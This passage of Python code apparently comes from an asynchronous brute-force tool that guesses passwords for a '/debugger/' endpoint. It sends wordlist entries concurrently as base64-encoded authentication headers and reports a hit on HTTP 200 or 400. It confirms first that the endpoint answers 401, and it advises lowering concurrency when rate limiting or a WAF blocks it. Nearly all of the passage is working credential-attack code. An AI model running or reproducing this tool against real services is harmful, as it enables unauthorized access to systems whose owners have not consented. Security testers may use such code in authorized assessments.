                headers["X-Debugger-Authentication"] = base64.b64encode(pw.encode()).decode()
            try:
                r = await c.post(base + "/debugger/", json={}, headers=headers)
                return r.status_code
            except Exception:
                return 0

        pre = await hit_code(None)
        if pre == 404:
            yield {"type": "done", "mounted": False, "found": None, "attempts": 0,
                   "msg": "/debugger/ not mounted (404) — nothing to brute force"}
            return
        if pre != 401:
            yield {"type": "done", "mounted": True, "found": None, "attempts": 0, "reliable": False,
                   "msg": f"unauth POST /debugger/ -> {pre} (expected 401). Reject-oracle "
                          "unreliable (WAF/redirect/login?), aborting to avoid false positives"}
            return
        yield {"type": "info", "msg": "/debugger/ mounted; unauth -> 401 (oracle OK). brute starting…"}

        found = None
        tried = anomalies = 0
        rl_warned = False
        i = 0
        while i < total and found is None:
            batch = wl[i:i + conc]
            codes = await asyncio.gather(*[hit_code(w) for w in batch])
            for w, sc in zip(batch, codes):
                tried += 1
                if found is None and sc in (200, 400):
                    found = w
                    yield {"type": "hit", "password": w, "attempt": tried, "code": sc}
                elif sc == 401:
                    pass
                else:
                    anomalies += 1
                    if anomalies <= 5:
                        yield {"type": "anomaly", "word": w, "code": sc}
                    if sc in (429, 503, 502) and not rl_warned:
                        rl_warned = True
                        yield {"type": "warn", "msg": f"got HTTP {sc} — likely rate-limited/WAF; "
                                                      "lower concurrency or slow down"}
            i += len(batch)
            yield {"type": "progress", "tried": tried, "total": total, "found": found}
        yield {"type": "done", "mounted": True, "found": found, "attempts": tried, "anomalies": anomalies}
